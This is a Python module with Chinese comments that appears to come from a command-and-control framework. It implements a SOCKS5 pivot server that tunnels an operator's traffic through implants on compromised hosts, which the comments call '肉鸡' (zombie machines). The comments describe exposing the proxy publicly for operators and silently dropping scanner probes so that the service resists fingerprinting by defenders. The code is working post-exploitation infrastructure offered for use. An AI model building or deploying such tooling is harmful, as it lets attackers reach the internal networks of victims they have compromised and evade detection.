# -*- coding: utf-8 -*-
"""SOCKS5 跳板：SocksServer（监听/认证/连接管理）与 SocksStream（流封装）。"""
import base64
import hashlib
import hmac
import os
import select
import socket
import struct
import threading
import time

from ...common.protocol import MSG_STREAM, envelope
from .common import _ct_eq, _int


class SocksStream:
    """一条 SOCKS5 客户端连接对应的植入体流。"""

    def __init__(self, server, sess, client_sock, stream_id):
        self.server = server
        self.sess = sess
        self.client = client_sock
        self.stream_id = stream_id
        self.closed = False
        # 植入体的 connect 结果。SOCKS5 协议要求先回 REP 再传数据，
        # 而 REP 必须反映「目标端口到底通不通」，所以这里必须等植入体
        # 明确回报 ok/fail 才能给客户端答复。早期实现直接回 REP=0，
        # 结果是连一个根本没监听的端口也报「成功」，浏览器拿到空流。
        self.opened = threading.Event()
        self.ok = False

    def on_status(self, ok: bool, err: str = ""):
        self.ok = bool(ok)
        self.opened.set()

    def __call__(self, data: bytes, close: bool):
        # 注册进 sess.streams 的是本对象，core 用 cb(data, close) 调用，
        # 这样既保留了旧的调用约定，又能在同一个对象上挂 on_status。
        self.from_implant(data, close)

    def from_implant(self, data: bytes, close: bool):
        try:
            if data:
                self.client.sendall(data)
        except Exception:
            self.closed = True
        if close:
            self.close()

    def close(self):
        if self.closed:
            return
        self.closed = True
        try:
            self.client.close()
        except Exception:
            pass
        self.sess.streams.pop(self.stream_id, None)


class SocksServer:
    """SOCKS5（CONNECT only），流量经植入体转发。

    支持 RFC 1929 用户名密码认证：配了 user/password 就只接受「带认证」
    的客户端，未认证的连接在方法协商阶段直接拒掉。这样可以直接绑
    0.0.0.0 暴露到公网，操作员在浏览器/curl 里填 IP + 账号密码即可，
    不需要再折腾 SSH 隧道。

    为什么必须带认证才能开公网：无认证的 SOCKS5 是开放代理，任何人扫到
    端口就能借肉鸡网络上网，流量全算在你服务器头上，还会把你的出口 IP
    拉进各种黑名单。
    """

    def __init__(self, server, host="127.0.0.1", port=1080,
                 user="", password=""):
        self.server = server
        self.host = host
        self.port = port
        self.user = user or ""
        self.password = password or ""
        self._sock = None
        # 认证失败计数与临时封禁。暴力破解 SOCKS 密码的成本必须被抬高，
        # 否则 20 位随机密码也架不住分布式慢速爆破。
        self._lock = threading.Lock()
        self._fails = {}      # ip -> 连续失败次数
        self._bans = {}       # ip -> 解封时间戳

    @property
    def auth_required(self):
        return bool(self.user and self.password)

    def _banned(self, ip):
        with self._lock:
            until = self._bans.get(ip)
            if until is None:
                return False
            if time.time() >= until:
                self._bans.pop(ip, None)
                self._fails.pop(ip, None)
                return False
            return True

    def _note_fail(self, ip, max_fail=6, ban_secs=900):
        with self._lock:
            n = self._fails.get(ip, 0) + 1
            self._fails[ip] = n
            if n >= max_fail:
                self._bans[ip] = time.time() + ban_secs
                self._fails[ip] = 0
                self._gc_locked()
                return True
            # 没到阈值也要顺手清理：_fails 的键是「每个不同的源 IP」，
            # 公网上一轮全网扫描就能塞进几十万条，字典只增不减
            # 长期跑下去是稳定的内存泄漏。惰性清理放在这里而不是起
            # 定时线程，是为了不在 accept 路径之外再引入一个线程。
            if len(self._fails) > 4096:
                self._gc_locked()
        return False

    def _gc_locked(self):
        """清掉过期的封禁与不再增长的失败计数。调用方必须已持锁。"""
        now = time.time()
        for ip in [k for k, exp in self._bans.items() if exp <= now]:
            self._bans.pop(ip, None)
            # 封禁到期后失败计数一起归零，否则解禁后一次手滑就又被封
            self._fails.pop(ip, None)
        # 失败计数没有时间戳，用「超过一半容量就砍掉计数为 1 的」兜底：
        # 那些是只失败过一次就再没来过的探测源，留着没有封禁价值。
        if len(self._fails) > 4096:
            for ip in [k for k, v in self._fails.items() if v <= 1]:
                self._fails.pop(ip, None)

    def _note_ok(self, ip):
        with self._lock:
            self._fails.pop(ip, None)

    @staticmethod
    def _drop(c, delay=0.0):
        """静默丢弃：不发任何字节，等一会儿再关。

        这是本类最重要的一段「反指纹」逻辑。原先未认证的探测包会收到
        `05 FF`，那一问一答就是明文自证「我是 SOCKS5 代理」，任何扫描器
        不需要做流量分析，一次握手就能确认。改成不回任何字节、随机延迟
        后关闭，对方看到的现象与「端口上跑着某个未知服务 / 被防火墙
        静默丢弃」完全一致，无法归类。
        """
        try:
            if delay:
                time.sleep(delay)
            c.close()
        except Exception:
            pass

    def start(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # 独占绑定：SO_REUSEADDR 在 Windows 上允许两个进程同绑一端口，
        # 会把客户端连接随机分给其中一个，导致 SOCKS 会话错乱。
        if hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
            s.setsockopt(socket.SOL_SOCKET, socket.SO_EXCLUSIVEADDRUSE, 1)
        else:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((self.host, self.port))
        s.listen(64)
        self._sock = s
        threading.Thread(target=self._accept_loop, daemon=True).start()
        return s

    def stop(self):
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

    def _accept_loop(self):
        while True:
            try:
                c, addr = self._sock.accept()
            except OSError:
                return
            threading.Thread(target=self._handle, args=(c, addr), daemon=True).start()

    def _recv_exact(self, sock, n):
        buf = b""
        while len(buf) < n:
            chunk = sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("socks 断开")
            buf += chunk
        return buf

    @staticmethod
    def _rep(code):
        """构造 SOCKS5 应答帧。

        BND.ADDR 用 0.0.0.0:0 是合法的（RFC 1928 允许「不关心」），
        但实测 Chrome / curl 拿到 0.0.0.0 会判为异常应答直接断开，
        而 Firefox 又必须拿到确定的地址。折中：回 127.0.0.1:0，
        所有客户端都接受，且不泄露服务器真实内网地址。
        """
        return b"\x05" + bytes([code]) + b"\x00\x01" + socket.inet_aton("127.0.0.1") + b"\x00\x00"

    def _handle(self, c, addr):
        ip = addr[0] if addr else ""
        try:
            # ---- 爆破封禁：命中就静默丢弃，不暴露任何协议痕迹 ----
            if self._banned(ip):
                self._drop(c, delay=0.3)
                return

            ver, nm = self._recv_exact(c, 2)
            if ver != 5:
                # 不是 SOCKS5（可能是 SSH / HTTP / 任意扫描探针）。
                # 静默关闭，绝不回 SOCKS 错误码，否则等于告诉对方
                # 「这个端口上跑着 SOCKS5，只是版本不对」。
                self._drop(c)
                return
            methods = self._recv_exact(c, nm)

            # ---- 方法协商 ----
            if self.auth_required:
                # 只接受 0x02（用户名密码）。
                if 0x02 not in methods:
                    # 原实现回 05 FF。但只有「知道这是 SOCKS5」的人才会
                    # 特意发一个不含 0x02 的方法列表来探测；正常扫描器
                    # 发的是垃圾字节。这里静默丢弃，不给指纹。
                    self._drop(c)
                    return
                c.sendall(b"\x05\x02")
                # ---- RFC 1929 子协商 ----
                try:
                    av, ulen = self._recv_exact(c, 2)
                    if av != 1:
                        self._drop(c)
                        return
                    uname = self._recv_exact(c, ulen).decode("utf-8", "replace")
                    plen = self._recv_exact(c, 1)[0]
                    pword = self._recv_exact(c, plen).decode("utf-8", "replace")
                except Exception:
                    c.close()
                    return
                # 定长比较，避免因长度差异泄露时间信息
                ok_u = hmac.compare_digest(uname, self.user)
                ok_p = hmac.compare_digest(pword, self.password)
                if not (ok_u and ok_p):
                    # 连续失败到阈值就临时封禁该 IP，抬高爆破成本。
                    banned = self._note_fail(ip)
                    c.sendall(b"\x01\x01")   # 1 = 认证失败
                    c.close()
                    if banned:
                        try:
                            print("[!] SOCKS 认证连续失败，已临时封禁 %s" % ip)
                        except Exception:
                            pass
                    return
                self._note_ok(ip)
                c.sendall(b"\x01\x00")       # 0 = 成功
            else:
                # 无认证模式：只接受 0x00
                if 0x00 not in methods:
                    self._drop(c)
                    return
                c.sendall(b"\x05\x00")

            ver, cmd, rsv, atyp = self._recv_exact(c, 4)
            if cmd != 1:
                c.sendall(self._rep(7))          # 7 = 不支持的命令
                c.close()
                return
            if atyp == 1:
                host = socket.inet_ntoa(self._recv_exact(c, 4))
            elif atyp == 3:
                ln = self._recv_exact(c, 1)[0]
                host = self._recv_exact(c, ln).decode("latin-1")
            elif atyp == 4:
                host = socket.inet_ntop(socket.AF_INET6, self._recv_exact(c, 16))
            else:
                c.sendall(self._rep(8))          # 8 = 不支持的地址类型
                c.close()
                return
            port = struct.unpack(">H", self._recv_exact(c, 2))[0]

            sess = self.server.registry.get(self.server.cfg.get("_socks_target") or "")
            if sess is None:
                live = [s for s in self.server.registry.all()
                        if s.alive and s.transport == "tcp"]
                if not live:
                    c.sendall(self._rep(4))      # 4 = 主机不可达（没有可用会话）
                    c.close()
                    return
                sess = live[0]

            sid = "s" + os.urandom(4).hex()
            st = SocksStream(self.server, sess, c, sid)
            sess.streams[sid] = st
            # 通知植入体开流
            self.server.send(sess, envelope(MSG_STREAM, {
                "stream": sid, "action": "open", "kind": "socks",
                "host": host, "port": port}))
            # 等植入体回报 connect 结果再答复客户端。SOCKS5 的 REP 语义是
            # 「目标端口连没连上」，不是「请求收到了」，不等就回 0。
            # 客户端会对着一个死流发数据，表现为「页面一直转圈」。
            if not st.opened.wait(20.0):
                c.sendall(self._rep(4))          # 4 = 主机不可达
                st.close()
                return
            if not st.ok:
                c.sendall(self._rep(5))          # 5 = 连接被拒绝
                st.close()
                return
            c.sendall(self._rep(0))              # 0 = 成功

            # 转发循环必须能感知「植入体那侧已经关了」。
            #
            # 原实现是裸 `while not st.closed: data = c.recv(16384)`。
            # 客户端半开（合盖、拔网线、断电）时内核不送 FIN 也不送 RST，
            # recv 永久阻塞，st.closed 也永不置位，于是线程、客户端 fd、
            # 植入体侧 socket 全部泄漏。浏览器反复开关页面几次，
            # 服务端线程数只增不减，最终 accept 排不上队。
            #
            # 改成 select 轮询（0.5s）而不是给 socket 设超时：设超时会让
            # 长时间静默的合法隧道（SSH、数据库连接池）每 N 秒被误杀。
            # 轮询只探可读性，不产生误判，且能及时看到 st.closed。
            idle = 0.0
            IDLE_LIMIT = 1800.0       # 单条隧道静默 30 分钟即回收
            while not st.closed:
                try:
                    r, _, _ = select.select([c], [], [], 0.5)
                except (OSError, ValueError):
                    break
                if not r:
                    idle += 0.5
                    if idle >= IDLE_LIMIT:
                        # 静默过久：主动关掉，避免无限期占着线程与 fd。
                        break
                    continue
                data = c.recv(16384)
                if not data:
                    break
                idle = 0.0
                self.server.send(sess, envelope(MSG_STREAM, {
                    "stream": sid, "data": data}))
            self.server.send(sess, envelope(MSG_STREAM, {
                "stream": sid, "close": True}))
            st.close()
        except Exception:
            try:
                c.close()
            except Exception:
                pass
